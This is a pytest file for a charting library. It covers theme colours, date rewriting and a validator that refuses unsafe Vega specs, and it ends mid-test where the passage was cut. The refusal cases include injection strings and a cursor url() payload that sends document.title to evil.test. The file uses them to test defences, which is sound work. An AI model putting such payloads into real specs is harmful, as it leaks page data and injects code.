from __future__ import annotations

import itertools

import pytest

from analyst.charts.compiled import COMPILED_FUNCTIONS, check_compiled
from analyst.charts.theme import (
    contrast_ratio,
    prepare_dates,
    resolve_theme,
    theme_colors,
    theme_config,
)
from analyst.errors import InvalidRequestError


def test_roles_resolve_in_both_themes():
    spec = {
        "data": {"name": "main"},
        "mark": {"type": "line", "color": "predicted", "point": {"fill": "measured", "stroke": "comparison"}},
        "encoding": {
            "x": {"field": "d", "type": "temporal"},
            "y": {"field": "y", "type": "quantitative"},
            "color": {
                "field": "c",
                "type": "nominal",
                "scale": {"domain": ["A", "B"], "range": ["cat-1", "cat-2"]},
                "condition": {"param": "sel", "value": "range"},
                "value": "cat-3",
            },
        },
    }
    light = resolve_theme(spec, "light")
    night = resolve_theme(spec, "night")
    assert light["mark"]["color"] == "#c8322b"
    assert night["mark"]["color"] == "#e0574b"
    assert light["mark"]["point"] == {"fill": "#2f6fa8", "stroke": "#9a5b2a"}
    assert night["mark"]["point"] == {"fill": "#6ea6d8", "stroke": "#cf9a62"}
    assert light["encoding"]["color"]["scale"]["range"] == ["#2f6fa8", "#663c19"]
    assert light["encoding"]["color"]["condition"]["value"] == "#d6e5f1"
    assert light["encoding"]["color"]["value"] == "#467328"
    assert light["config"]["font"] == "Public Sans"
    assert "#c8322b" not in light["config"]["range"]["category"]
    assert "#e0574b" not in night["config"]["range"]["category"]
    # Point 6 (I3) + A.3: ordinal starts at a stop with at least 2:1 contrast against the paper,
    # and the ordinal range is the tail of the sequential ramp. Heatmaps keep the full ramp.
    for theme_name, resolved in (("light", light), ("night", night)):
        paper = resolved["config"]["background"]
        ramp = resolved["config"]["range"]["ramp"]
        ordinal = resolved["config"]["range"]["ordinal"]
        assert ordinal == ramp[len(ramp) - len(ordinal) :]
        assert contrast_ratio(ordinal[0], paper) >= 2.0, (theme_name, ordinal[0], paper)
        assert contrast_ratio(ramp[0], paper) < 2.0, (theme_name, ramp[0], paper)
        assert resolved["config"]["range"]["heatmap"] == ramp
        assert resolved["config"]["range"]["diverging"] == ramp
        assert resolved["config"]["range"]["cyclical"] == ramp
    assert light["config"]["range"]["ordinal"] != light["config"]["range"]["ramp"]
    assert light["config"]["legend"]["gradientStrokeColor"] == "#cfccc2"
    assert night["config"]["legend"]["gradientStrokeColor"] == "#2e3540"

    # Lone ["sequential"] expands to the 9-stop ramp.
    seq_spec = {"data": {"name": "main"}, "mark": "rect", "encoding": {"color": {"field": "y", "scale": {"range": ["sequential"]}}}}
    resolved_seq = resolve_theme(seq_spec, "light")
    assert len(resolved_seq["encoding"]["color"]["scale"]["range"]) == 9
    assert resolved_seq["encoding"]["color"]["scale"]["range"] == resolved_seq["config"]["range"]["ramp"]

    # Original input is never mutated.
    assert spec["mark"]["color"] == "predicted"
    with pytest.raises(ValueError, match="unknown theme"):
        resolve_theme(spec, "sepia")  # type: ignore[arg-type]


def test_category_named_predicted_never_turns_red():
    spec = {
        "data": {"name": "main"},
        "title": "predicted vs measured",
        "mark": "bar",
        "encoding": {
            "x": {"field": "c", "type": "nominal"},
            "y": {"field": "y", "type": "quantitative"},
            "color": {
                "datum": "predicted",
                "scale": {"domain": ["predicted", "measured"]},
            },
        },
    }
    resolved = resolve_theme(spec, "light")
    assert resolved["title"] == "predicted vs measured"
    assert resolved["encoding"]["color"]["datum"] == "predicted"
    assert resolved["encoding"]["color"]["scale"]["domain"] == ["predicted", "measured"]
    assert "#c8322b" not in resolved["config"]["range"]["category"]


def test_date_only_strings_rewritten_never_text():
    spec = {
        "data": {"name": "main"},
        "title": "Peak on 2025-01-01",
        "description": "Since 2025-01-01",
        "transform": [
            {"filter": "datum.d >= '2025-01-01'"},
            {"filter": {"field": "d", "range": ["2025-01-01", "2025-02-01"]}},
            {"filter": {"and": [{"field": "d", "equal": "2025-01-05"}]}},
            {"filter": {"field": "s", "equal": "2025-01-05"}},
        ],
        "mark": "rule",
        "encoding": {
            "x": {
                "datum": "2025-01-01",
                "scale": {"domain": ["2025-01-01", "2025-03-01"]},
                "axis": {"title": "From 2025-01-01", "values": ["2025-01-01", "2025-02-01"]},
            },
            "color": {
                "field": "d",
                "legend": {"title": "Date 2025-01-01", "values": ["2025-01-01"]},
            },
            "opacity": {
                "condition": {"test": {"field": "d", "gte": "2025-01-10"}, "value": 1},
                "value": 0.5,
            },
        },
    }
    # C.1: with no date columns in force, filter strings are not rewritten (a bare datum on a
    # position channel is still a date value, but no column string moves).
    assert prepare_dates(spec)["transform"][0]["filter"] == "datum.d >= '2025-01-01'"
    assert prepare_dates(spec)["transform"][1]["filter"] == {"field": "d", "range": ["2025-01-01", "2025-02-01"]}

    # With d a date column and s plain text, only d's strings are rewritten (C.1, D.3).
    out = prepare_dates(spec, {"main": {"d": False}})
    assert out["title"] == "Peak on 2025-01-01"
    assert out["description"] == "Since 2025-01-01"
    assert out["transform"][0]["filter"] == "datum.d >= '2025-01-01T00:00:00'"
    assert out["transform"][1]["filter"] == {
        "field": "d",
        "timeUnit": "yearmonthdate",
        "range": ["2025-01-01T00:00:00", "2025-02-01T00:00:00"],
    }
    assert out["transform"][2]["filter"]["and"][0] == {
        "field": "d",
        "timeUnit": "yearmonthdate",
        "equal": "2025-01-05T00:00:00",
    }
    # Text that stays text keeps its strings: s is not a date column in force.
    assert out["transform"][3]["filter"] == {"field": "s", "equal": "2025-01-05"}
    # Datum on a date/temporal channel becomes a Vega-Lite DateTime object; domain and axis.values stay strings.
    assert out["encoding"]["x"]["datum"] == {"year": 2025, "month": 1, "date": 1}
    assert out["encoding"]["x"]["scale"]["domain"] == ["2025-01-01T00:00:00", "2025-03-01T00:00:00"]
    assert out["encoding"]["x"]["axis"]["title"] == "From 2025-01-01"
    assert out["encoding"]["x"]["axis"]["values"] == ["2025-01-01T00:00:00", "2025-02-01T00:00:00"]
    assert out["encoding"]["color"]["legend"]["title"] == "Date 2025-01-01"
    assert out["encoding"]["color"]["legend"]["values"] == ["2025-01-01T00:00:00"]
    assert out["encoding"]["opacity"]["condition"]["test"] == {
        "field": "d",
        "timeUnit": "yearmonthdate",
        "gte": "2025-01-10T00:00:00",
    }
    # resolve_theme itself does not rewrite dates (prepare_dates is the single entry point).
    raw_themed = resolve_theme(spec, "light")
    assert raw_themed["encoding"]["x"]["datum"] == "2025-01-01"


def test_prepare_dates_datum_datetime_rules():
    # Temporal datum with time of day includes hours/minutes/seconds.
    spec_time = {
        "data": {"name": "m"},
        "mark": "rule",
        "encoding": {"x": {"datum": "2025-02-01 14:30:45", "type": "temporal"}},
    }
    assert prepare_dates(spec_time)["encoding"]["x"]["datum"] == {
        "year": 2025,
        "month": 2,
        "date": 1,
        "hours": 14,
        "minutes": 30,
        "seconds": 45,
    }
    # Sibling layer shares temporal axis -> datum without explicit type also becomes DateTime object.
    spec_layer = {
        "data": {"name": "m"},
        "layer": [
            {"mark": "line", "encoding": {"x": {"field": "d", "type": "temporal"}, "y": {"field": "y", "type": "quantitative"}}},
            {"mark": "rule", "encoding": {"x": {"datum": "2025-02-01"}}},
        ],
    }
    out_layer = prepare_dates(spec_layer, {"m": {"d": False}})
    assert out_layer["layer"][1]["encoding"]["x"]["datum"] == {"year": 2025, "month": 2, "date": 1}
    # Nominal / ordinal datum without timeUnit stays plain text even in a layer with a date column.
    for ch_type in ("nominal", "ordinal"):
        spec_nom = {
            "data": {"name": "m"},
            "mark": "rule",
            "encoding": {"x": {"datum": "2025-02-01", "type": ch_type}},
        }
        assert prepare_dates(spec_nom, {"m": {"d": False}})["encoding"]["x"]["datum"] == "2025-02-01"
    # Datum with timeUnit becomes a DateTime object holding only the unit's fields (D.4).
    spec_tu = {
        "data": {"name": "m"},
        "mark": "rule",
        "encoding": {"x": {"datum": "2025-02", "type": "ordinal", "timeUnit": "yearmonth"}},
    }
    assert prepare_dates(spec_tu, {"m": {"d": False}})["encoding"]["x"]["datum"] == {"year": 2025, "month": 2}
    for time_unit, unit_datum in (
        ("year", {"year": 2025}),
        ("month", {"month": 2}),
        ("quarter", {"quarter": 1}),
        ("date", {"date": 1}),
        ("day", {"day": 6}),
    ):
        spec_unit = {
            "data": {"name": "m"},
            "mark": "rule",
            "encoding": {"x": {"datum": "2025-02-01", "type": "ordinal", "timeUnit": time_unit}},
        }
        assert prepare_dates(spec_unit, {"m": {"d": False}})["encoding"]["x"]["datum"] == unit_datum
    # scale.domain and axis.values remain strings.
    spec_dom = {
        "data": {"name": "m"},
        "mark": "point",
        "encoding": {
            "x": {
                "field": "d",
                "type": "temporal",
                "scale": {"domain": ["2025-01-01", "2025-02-01"]},
                "axis": {"values": ["2025-01-15"]},
            }
        },
    }
    out_dom = prepare_dates(spec_dom, {"m": {"d": False}})
    assert out_dom["encoding"]["x"]["scale"]["domain"] == ["2025-01-01T00:00:00", "2025-02-01T00:00:00"]
    assert out_dom["encoding"]["x"]["axis"]["values"] == ["2025-01-15T00:00:00"]
    # Point 6 (I3): datum on colour or text channels is NEVER turned into a DateTime object.
    for ch in ("color", "fill", "stroke", "text", "tooltip"):
        spec_no_dt = {
            "data": {"name": "m"},
            "mark": "line",
            "encoding": {ch: {"datum": "2025-01-05"}},
        }
        assert prepare_dates(spec_no_dt, {"m": {"d": False}})["encoding"][ch]["datum"] == "2025-01-05"


def test_prepare_dates_injects_timeunit_for_date_predicates():
    spec = {
        "data": {"name": "m"},
        "transform": [
            {"filter": {"field": "d", "gte": "2025-01-05"}},
            {"filter": {"and": [{"field": "dt", "gte": "2025-01-05"}]}},
            {"filter": {"field": "d", "gte": "2025-01-05 14:30:00"}},
            {"filter": {"field": "d", "timeUnit": "yearmonth", "gte": "2025-01-05"}},
            {"filter": {"field": "d", "valid": True}},
            {"filter": {"field": "y", "gte": 5}},
            {"filter": {"field": "mon", "equal": "2025-02"}},
        ],
        "mark": "point",
        "encoding": {
            "x": {"field": "d", "type": "temporal"},
            "y": {"field": "y", "type": "quantitative"},
            "opacity": {
                "condition": {"test": {"field": "d", "range": ["2025-01-02", "2025-01-04"]}, "value": 1},
                "value": 0.2,
            },
        },
    }
    date_cols = {"m": {"d": False, "dt": True, "mon": False}}
    out = prepare_dates(spec, date_cols)
    tx = [t["filter"] for t in out["transform"]]
    assert tx[0] == {"field": "d", "timeUnit": "yearmonthdate", "gte": "2025-01-05T00:00:00"}
    # D.3: a date-only bound on an hourly column means the whole day, so it matches at day grain.
    assert tx[1] == {"and": [{"field": "dt", "timeUnit": "yearmonthdate", "gte": "2025-01-05T00:00:00"}]}
    assert tx[2] == {"field": "d", "timeUnit": "yearmonthdatehoursminutesseconds", "gte": "2025-01-05T14:30:00"}
    # D.4: a timeUnit predicate compares at that unit's grain, so the bound holds only that unit.
    assert tx[3] == {"field": "d", "timeUnit": "yearmonth", "gte": {"year": 2025, "month": 1}}
    assert tx[4] == {"field": "d", "valid": True}
    assert tx[5] == {"field": "y", "gte": 5}
    assert tx[6] == {"field": "mon", "timeUnit": "yearmonthdate", "equal": "2025-02-01T00:00:00"}
    assert out["encoding"]["opacity"]["condition"]["test"] == {
        "field": "d",
        "timeUnit": "yearmonthdate",
        "range": ["2025-01-02T00:00:00", "2025-01-04T00:00:00"],
    }
    # Original input is never mutated.
    assert "timeUnit" not in spec["transform"][0]["filter"]


def test_prepare_dates_wall_clock_text_order_and_null():
    # C.2 / R25: a zone-aware value drops the zone and keeps the wall clock, never shifting the day.
    spec = {
        "data": {"name": "m"},
        "mark": "point",
        "transform": [
            {"filter": {"field": "d", "oneOf": ["2025-01-01T00:00:00+02:00", "2025-01-02T00:00:00Z"]}},
            {"filter": {"not": {"field": "d", "equal": None}}},
        ],
        "encoding": {
            "x": {"field": "d", "type": "temporal"},
            "y": {"field": "y", "type": "quantitative"},
            "text": {"field": "d", "type": "nominal"},
            "tooltip": [{"field": "d", "type": "nominal"}],
            "color": {"field": "d", "type": "nominal", "sort": ["2025-01-03", "2025-01-01"]},
        },
    }
    out = prepare_dates(spec, {"m": {"d": True}})
    assert out["transform"][0]["filter"]["oneOf"] == ["2025-01-01T00:00:00", "2025-01-02T00:00:00"]
    # C.6 / M4: a null operand gets no timeUnit (it would match nothing otherwise).
    assert out["transform"][1]["filter"] == {"not": {"field": "d", "equal": None}}
    # C.1 / I6: a sort list on a real date column is rewritten so it orders the datetime cells.
    assert out["encoding"]["color"]["sort"] == ["2025-01-03T00:00:00", "2025-01-01T00:00:00"]
    # C.5 / I8: a nominal text or tooltip on a date column gets a time format from us, never milliseconds.
    assert out["encoding"]["text"]["format"] == "%Y-%m-%d %H:%M:%S"
    assert out["encoding"]["text"]["formatType"] == "time"
    assert out["encoding"]["tooltip"][0]["formatType"] == "time"
    # Text that stays text keeps its order untouched.
    text_out = prepare_dates(
        {
            "data": {"name": "m"},
            "mark": "bar",
            "encoding": {"x": {"field": "s", "type": "nominal", "sort": ["2025-01-03", "2025-01-01"]}},
        },
        {"m": {"d": False}},
    )
    assert text_out["encoding"]["x"]["sort"] == ["2025-01-03", "2025-01-01"]
    # A date-only text column still gets its nominal label as written (date only, no time).
    day_out = prepare_dates(
        {
            "data": {"name": "s"},
            "mark": "text",
            "encoding": {"x": {"field": "d", "type": "temporal"}, "text": {"field": "d", "type": "nominal"}},
        },
        {"s": {"d": False}},
    )
    assert day_out["encoding"]["text"]["format"] == "%Y-%m-%d"


def test_prepare_dates_follows_derived_date_columns_and_time_units():
    # D.2 / D.4: a column derived from a date by timeUnit, and timeUnit predicates, get date handling.
    spec = {
        "data": {"name": "m"},
        "transform": [
            {"timeUnit": "yearmonthdate", "field": "d", "as": "dd"},
            {"filter": {"not": {"field": "dd", "lt": "2025-01-05"}}},
            {"window": [{"op": "first_value", "field": "d", "as": "dfirst"}], "frame": [0, 0]},
            {"filter": {"field": "d", "timeUnit": "quarter", "equal": "2025-04-02"}},
            {"filter": {"field": "d", "timeUnit": "month", "equal": "2025-01-05"}},
            {"filter": {"field": "d", "timeUnit": "day", "equal": "monday"}},
        ],
        "mark": "point",
        "encoding": {
            "x": {"field": "d", "type": "temporal"},
            "y": {"field": "dfirst", "type": "temporal"},
        },
    }
    out = prepare_dates(spec, {"m": {"d": False}})
    tx = [t["filter"] for t in out["transform"] if "filter" in t]
    # dd keeps hours off, so the bound matches whole days (6 of 10) - same handling as d itself.
    assert tx[0] == {"not": {"field": "dd", "timeUnit": "yearmonthdate", "lt": "2025-01-05T00:00:00"}}
    assert tx[1] == {"field": "d", "timeUnit": "quarter", "equal": {"quarter": 2}}
    assert tx[2] == {"field": "d", "timeUnit": "month", "equal": {"month": 1}}
    # A day name is not a date literal: it is kept as written.
    assert tx[3] == {"field": "d", "timeUnit": "day", "equal": "monday"}


@pytest.mark.parametrize(
    ("name", "vega", "word"),
    [
        ("data url", {"data": [{"name": "a", "url": "http://127.0.0.1:9/x.csv"}]}, "data"),
        ("data entry not object", {"data": ["not_an_obj"]}, "must be an object"),
        ("values not a list", {"data": [{"name": "a", "values": "nope"}]}, "must be a list"),
        ("nested url", {"marks": [{"type": "rect", "encode": {"update": {"url": "http://x"}}}]}, "disallowed"),
        ("image mark", {"marks": [{"type": "image", "encode": {"update": {}}}]}, "mark type"),
        ("href encode", {"marks": [{"type": "rect", "encode": {"update": {"href": {"value": "https://evil"}}}}]}, "disallowed"),
        ("bad colour encode", {"marks": [{"type": "rect", "encode": {"update": {"fill": {"value": "#ff0000"}}}}]}, "outside the survey sheet theme"),
        ("bad colour background", {"background": "pink"}, "outside the survey sheet theme"),
        ("bad colour scale", {"scales": [{"name": "color", "range": ["#123456"]}], "marks": [{"type": "rect", "encode": {"update": {"fill": {"scale": "color", "value": 1}}}}]}, "outside the survey sheet theme"),
        ("warn in signal", {"signals": [{"name": "s", "update": "warn('x')"}]}, "disallowed function 'warn'"),
        ("bare unknown ident", {"signals": [{"name": "s", "update": "window"}]}, "unknown identifier 'window'"),
        ("unterminated string", {"signals": [{"name": "s", "update": "'unterminated"}]}, "unterminated string"),
        ("event filter func", {"signals": [{"name": "s", "on": [{"events": "click[warn('x')]", "update": "1"}]}]}, "disallowed function 'warn'"),
        ("event filter list", {"signals": [{"name": "s", "on": [{"events": [{"type": "click", "filter": ["warn('x')"]}], "update": "1"}]}]}, "disallowed function 'warn'"),
        ("member call", {"signals": [{"name": "s", "update": "datum.constructor()"}]}, "member call"),
        ("modify outside store", {"signals": [{"name": "s", "update": "modify('other', 1)"}]}, "modify()"),
        ("modify wrong store name in _modify signal", {"data": [{"name": "sel_store"}], "signals": [{"name": "sel_modify", "update": "modify('other_store', 1)"}]}, "modify()"),
        ("data non-store", {"data": [{"name": "main", "values": [{"y": 1}]}], "signals": [{"name": "s", "update": "data('main')"}]}, "data()"),
        ("data missing closing paren", {"data": [{"name": "sel_store"}], "signals": [{"name": "s", "update": "data('sel_store', 1)"}]}, "data()"),
        ("_store with values", {"data": [{"name": "sel_store", "values": [{"a": 1}]}], "signals": [{"name": "s", "update": "data('sel_store')"}]}, "data()"),
        ("generated domain name with values", {"data": [{"name": "column_domain", "values": [{"c": "A"}]}], "signals": [{"name": "s", "update": "length(data('column_domain'))"}]}, "data()"),
        ("generated concat domain with values", {"data": [{"name": "concat_0_column_domain", "values": [{"c": "A"}]}], "signals": [{"name": "s", "update": "length(data('concat_0_column_domain'))"}]}, "data()"),
        ("loader key", {"loader": {"baseURL": "https://evil"}}, "disallowed"),
        ("format csv in data", {"data": [{"name": "a", "format": {"type": "csv"}}]}, "data format"),
        ("format null type in data", {"data": [{"name": "a", "format": {"type": None}}]}, "data format"),
        ("format extra key", {"data": [{"name": "a", "format": {"type": "json", "property": "rows"}}]}, "data format"),
        ("format bad parse type", {"data": [{"name": "a", "format": {"type": "json", "parse": {"d": "utc:'%Y'"}}}]}, "data format"),
        ("format parse non-dict", {"data": [{"name": "a", "format": {"type": "json", "parse": ["d"]}}]}, "must be an object"),
        ("format non-dict", {"data": [{"name": "a", "format": "json"}]}, "data format"),
        ("bin fake signal expr", {"data": [{"name": "a", "values": [{"y": 1}], "transform": [{"type": "extent", "field": "y", "signal": "warn('x')"}]}]}, "disallowed function 'warn'"),
        ("lookup undeclared dataset", {"data": [{"name": "a", "values": [{"c": 1}], "transform": [{"type": "lookup", "from": "missing", "key": "c", "fields": ["c"], "values": ["label"]}]}]}, "not a declared dataset"),
        ("sequence transform", {"data": [{"name": "a", "values": [], "transform": [{"type": "sequence", "start": 0, "stop": 9}]}]}, "disallowed"),
        ("projection key", {"projections": [], "projection": {}}, "disallowed"),
        ("non-dict spec", "not a dict", "object"),
        # I1: strict expression tokenizer & allowlist structure
        ("regex literal hides call", {"marks": [{"type": "text", "encode": {"update": {"text": {"signal": "/'/ ? join(sequence(3),'-') : /'/"}}}}]}, "regex"),
        ("regex hides data()", {"marks": [{"type": "text", "encode": {"update": {"text": {"signal": "/'/ ? length(data('m')) : /'/"}}}}]}, "regex"),
        ("backslash outside string", {"signals": [{"name": "s", "update": "1 \\ 2"}]}, "backslash"),
        ("disallowed backslash escape", {"signals": [{"name": "s", "update": "'a\\tb'"}]}, "escape"),
        ("backtick template", {"signals": [{"name": "s", "update": "`hi`"}]}, "backtick"),
        ("line comment", {"signals": [{"name": "s", "update": "1 // c"}]}, "comment"),
        ("block comment", {"signals": [{"name": "s", "update": "1 /* c */"}]}, "comment"),
        ("semicolon", {"signals": [{"name": "s", "update": "1; 2"}]}, "semicolon"),
        ("non-ascii outside string", {"signals": [{"name": "s", "update": "1 + \u03b1"}]}, "non-ascii"),
        ("digits followed by letter", {"signals": [{"name": "s", "update": "12abc"}]}, "number"),
        ("signal init", {"signals": [{"name": "s", "init": "join(sequence(3),'-')"}]}, "disallowed"),
        ("on.events.filter string", {"signals": [{"name": "s", "value": 0, "on": [{"events": {"type": "click", "filter": "warn('x')"}, "update": "1"}]}]}, "disallowed function 'warn'"),
        ("on.events.between filter", {"signals": [{"name": "s", "value": 0, "on": [{"events": [{"type": "pointermove", "between": [{"type": "pointerdown", "filter": ["warn('x')"]}, {"type": "pointerup"}]}], "update": "1"}]}]}, "disallowed function 'warn'"),
        ("on.events.stream filter", {"signals": [{"name": "s", "value": 0, "on": [{"events": {"stream": {"type": "click", "filter": "warn('x')"}}, "update": "1"}]}]}, "disallowed function 'warn'"),
        ("on.events.merge filter", {"signals": [{"name": "s", "value": 0, "on": [{"events": {"merge": [{"type": "click", "filter": "warn('x')"}]}, "update": "1"}]}]}, "disallowed function 'warn'"),
        ("markname injection", {"signals": [{"name": "s", "value": 0, "on": [{"events": [{"type": "click", "markname": "x'||warn('x')||'"}], "update": "1"}]}]}, "markname"),
        ("marktype injection", {"signals": [{"name": "s", "value": 0, "on": [{"events": [{"type": "click", "marktype": "rect'||warn('x')"}], "update": "1"}]}]}, "marktype"),
        ("markrole injection", {"signals": [{"name": "s", "value": 0, "on": [{"events": [{"type": "click", "markrole": "mark'||warn('x')"}], "update": "1"}]}]}, "markrole"),
        ("source injection", {"signals": [{"name": "s", "value": 0, "on": [{"events": [{"type": "click", "source": "view'||warn('x')"}], "update": "1"}]}]}, "source"),
        ("selector @name injection", {"signals": [{"name": "s", "value": 0, "on": [{"events": "@x'||warn('x')||':click", "update": "1"}]}]}, "selector"),
        ("data.on trigger/insert", {"data": [{"name": "m", "values": [{"a": 1}], "on": [{"trigger": "warn('x')", "insert": "sequence(3)"}]}]}, "disallowed"),
        ("mark.on trigger", {"marks": [{"type": "rect", "on": [{"trigger": "warn('x')", "modify": "item"}]}]}, "disallowed"),
        ("cross transform", {"data": [{"name": "m", "values": [{"a": 1}], "transform": [{"type": "cross"}]}]}, "disallowed"),
        ("wordcloud transform", {"data": [{"name": "m", "values": [{"a": 1}], "transform": [{"type": "wordcloud"}]}]}, "disallowed"),
        ("unknown top key", {"bogus": 1}, "disallowed"),
        # I2: network through styles / cursor / bind / url( / event.view
        ("cursor url() mark", {"marks": [{"type": "rect", "cursor": "url(http://evil.test/x.cur), auto"}]}, "cursor"),
        ("cursor signal", {"signals": [{"name": "cursor", "value": "url(http://evil.test/x.cur), auto"}]}, "url("),
        ("encode cursor signal leak", {"marks": [{"type": "rect", "encode": {"update": {"cursor": {"signal": "'url(http://evil.test/?q='+event.view.document.title+'),auto'"}}}}]}, "cursor"),
        ("bind element", {"signals": [{"name": "s", "value": "", "bind": {"input": "text", "element": "body"}}]}, "disallowed"),
        ("url() in title", {"title": {"text": "background: url (http://evil.test/a)"}}, "url("),
        ("event.view member", {"signals": [{"name": "s", "update": "event.view"}]}, "event"),
        ("event bracket access", {"signals": [{"name": "s", "update": "event['view']"}]}, "event"),
        # I4: colour paths
        ("fill signal string", {"marks": [{"type": "rect", "encode": {"update": {"fill": {"signal": "'#ff0000'"}}}}]}, "colour"),
        ("fill field raw", {"marks": [{"type": "rect", "encode": {"update": {"fill": {"field": "c"}}}}]}, "colour"),
        ("fill gradient object", {"marks": [{"type": "rect", "encode": {"update": {"fill": {"value": {"gradient": "linear", "stops": [{"offset": 0, "color": "#ff0000"}]}}}}}]}, "colour"),
        ("fill url() signal", {"marks": [{"type": "rect", "encode": {"update": {"fill": {"signal": "'url(http://evil.test/#a)'"}}}}]}, "url("),
        ("scale scheme", {"scales": [{"name": "color", "type": "ordinal", "domain": [1], "range": {"scheme": "set1"}}], "marks": [{"type": "rect", "encode": {"update": {"fill": {"scale": "color", "value": 1}}}}]}, "range"),
        ("scale range signal", {"scales": [{"name": "color", "type": "ordinal", "domain": [1], "range": {"signal": "['#ff0000']"}}], "marks": [{"type": "rect", "encode": {"update": {"fill": {"scale": "color", "value": 1}}}}]}, "range"),
        ("concat_0_color range", {"scales": [{"name": "concat_0_color", "type": "ordinal", "domain": [1], "range": ["#ff0000"]}], "marks": [{"type": "rect", "encode": {"update": {"fill": {"scale": "concat_0_color", "value": 1}}}}]}, "outside the survey sheet theme"),
        ("fill via size scale", {"scales": [{"name": "size", "type": "ordinal", "domain": [1], "range": ["#ff0000"]}], "marks": [{"type": "rect", "encode": {"update": {"fill": {"scale": "size", "value": 1}}}}]}, "outside the survey sheet theme"),
        ("axis labelColor", {"axes": [{"scale": "x", "orient": "bottom", "labelColor": "#ff0000"}]}, "outside the survey sheet theme"),
        ("axis titleColor", {"axes": [{"scale": "x", "orient": "bottom", "title": "T", "titleColor": "#ff0000"}]}, "outside the survey sheet theme"),
        ("legend encode symbols fill", {"scales": [{"name": "color", "type": "ordinal", "domain": [1], "range": ["#2f6fa8"]}], "legends": [{"fill": "color", "encode": {"symbols": {"update": {"fill": {"value": "#ff0000"}}}}}]}, "outside the survey sheet theme"),
        ("legend symbolFillColor key", {"legends": [{"fill": "color", "symbolFillColor": "#ff0000"}]}, "disallowed legend key"),
        ("title color", {"title": {"text": "T", "color": "#ff0000"}}, "outside the survey sheet theme"),
        ("config color scalar", {"config": {"axis": {"labelColor": "#ff0000"}}}, "outside the survey sheet theme"),
        ("config.range.category", {"config": {"range": {"category": ["#ff0000"]}}}, "outside the survey sheet theme"),
        # A.2: computed brackets only on datum, and event reads only as event.<allowlisted member>
        ("computed bracket on member", {"signals": [{"name": "s", "update": "item[0]"}]}, "computed bracket"),
        ("computed bracket on member chain", {"signals": [{"name": "s", "update": "item.x[0]"}]}, "computed bracket"),
        ("event member chain", {"signals": [{"name": "s", "update": "event.item.mark.group"}]}, "member '.group'"),
        ("event in object value", {"signals": [{"name": "s", "update": "{a: event}.a"}]}, "event"),
        ("parenthesised event member", {"signals": [{"name": "s", "update": "(event).view"}]}, "event"),
    ],
)
def test_check_compiled_refusals(name: str, vega, word: str):
    with pytest.raises(InvalidRequestError) as exc:
        check_compiled(vega)
    assert word in exc.value.message.lower(), f"{name}: {exc.value.message!r}"
    assert exc.value.hint


def test_check_compiled_refuses_predicted_red_when_disallowed():
    vg = {"marks": [{"type": "rect", "encode": {"update": {"fill": {"value": "#c8322b"}}}}]}
    check_compiled(vg, allow_predicted=True)
    with pytest.raises(InvalidRequestError, match="outside the Survey Sheet theme"):
        check_compiled(vg, allow_predicted=False)
    # Also inside a scale range.
    vg_sc = {
        "scales": [{"name": "color", "type": "ordinal", "domain": [1], "range": ["#e0574b"]}],
        "marks": [{"type": "rect", "encode": {"update": {"fill": {"scale": "color", "value": 1}}}}],
    }
    with pytest.raises(InvalidRequestError, match="outside the Survey Sheet theme"):
        check_compiled(vg_sc, allow_predicted=False)


def test_check_compiled_allows_theme_and_scoped_selection_store():
    assert "warn" not in COMPILED_FUNCTIONS
    assert "modify" not in COMPILED_FUNCTIONS
    assert "data" not in COMPILED_FUNCTIONS
    assert "random" not in COMPILED_FUNCTIONS
    assert "#c8322b" in theme_colors("light")
    assert "#e0574b" in theme_colors("night")
    vg = {
        "background": theme_config("light")["background"],
        "data": [
            {"name": "sel_store"},
            {"name": "main", "values": [{"href": "safe_row_value", "color": "not_a_hex"}]},
        ],
        "signals": [
            {"name": "sel_tuple", "value": None},
            {"name": "sel_toggle", "value": False},
            {"name": "sel_modify", "on": [{"events": {"signal": "sel_tuple"}, "update": 'modify("sel_store", sel_toggle ? null : sel_tuple, sel_toggle ? null : true, sel_toggle ? sel_tuple : null)'}]},
        ],
        "marks": [
            {
                "type": "rect",
                "encode": {
                    "update": {
                        "fill": [
                            {"test": '!length(data("sel_store")) || vlSelectionIdTest("sel_store", datum)', "value": "#2f6fa8"},
                            {"value": "#9a5b2a"},
                        ]
                    }
                },
            }
        ],
    }
    check_compiled(vg)


def test_check_compiled_allows_quote_and_backslash_escapes():
    # A.1: \", \' and \\ read exactly as Vega reads them; other escapes stay refused.
    check_compiled(
        {
            "title": {"text": "She said \"go\" at 5'11"},
            "data": [{"name": "main", "values": [{"c": "O'Hare", "y": 1}]}],
            "signals": [
                {"name": "s", "value": 0, "update": "datum['c'] === \"5\\\" pipe\" ? 1 : 0"},
                {"name": "t", "value": 0, "update": "datum['c'] === 'back\\\\slash' ? 1 : 0"},
            ],
            "marks": [
                {
                    "type": "text",
                    "encode": {
                        "update": {
                            "text": {"signal": "datum['c'] + \" is \" + 'O\\'Hare'"},
                            "fill": {"value": "#2f6fa8"},
                        }
                    },
                }
            ],
        }
    )
    with pytest.raises(InvalidRequestError, match="disallowed string escape"):
        check_compiled({"signals": [{"name": "s", "update": "'a\\tb'"}]})
    with pytest.raises(InvalidRequestError, match="disallowed string escape"):
        check_compiled({"signals": [{"name": "s", "update": "'a\\u0041'"}]})


def test_check_compiled_allows_datum_member_index():
    # A.2: datum, a declared signal, and an allowlisted call result may use a numeric index -
    # Vega-Lite emits all three for interval selections. Arbitrary members may not.
    check_compiled(
        {
            "data": [{"name": "p_store"}],
            "signals": [
                {"name": "p_x", "value": [0, 1]},
                {"name": "s", "value": 0, "update": "datum.value[0]"},
                {"name": "t", "value": 0, "update": "p_x[0] === p_x[1] ? 1 : 0"},
                {"name": "u", "value": 0, "update": "invert('x', p_x)[0]"},
            ],
        }
    )


def test_check_compiled_allows_json_parse_format():
    vg = {
        "data": [
            {
                "name": "f",
                "values": [{"d": "2025-01-01T00:00:00", "y": 1}],
                "format": {
                    "type": "json",
                    "parse": {"d": "date", "y": "number", "ok": "boolean", "s": "string", "skip": None},
                },
            }
        ]
    }
    check_compiled(vg)


@pytest.mark.parametrize("handles", [1, 2])
@pytest.mark.parametrize(
    "transform",
    [
        "aggregate",
        "joinaggregate",
        "window",
        "calculate",
        "filter",
        "bin",
        "timeUnit",
        "fold",
        "lookup",
        "regression",
        "density",
    ],
)
def test_check_compiled_all_eleven_task2_transforms(transform: str, handles: int):
    import vl_convert as vlc

    rows_m = [
        {"d": f"2025-01-{i:02d}T00:00:00", "x": float(i), "y": float(i * 2), "z": float(i + 5), "c": "A" if i % 2 else "B"}
        for i in range(1, 11)
    ]
    rows_z = [{"c": "A", "label": "First"}, {"c": "B", "label": "Second"}]

    tx_map = {
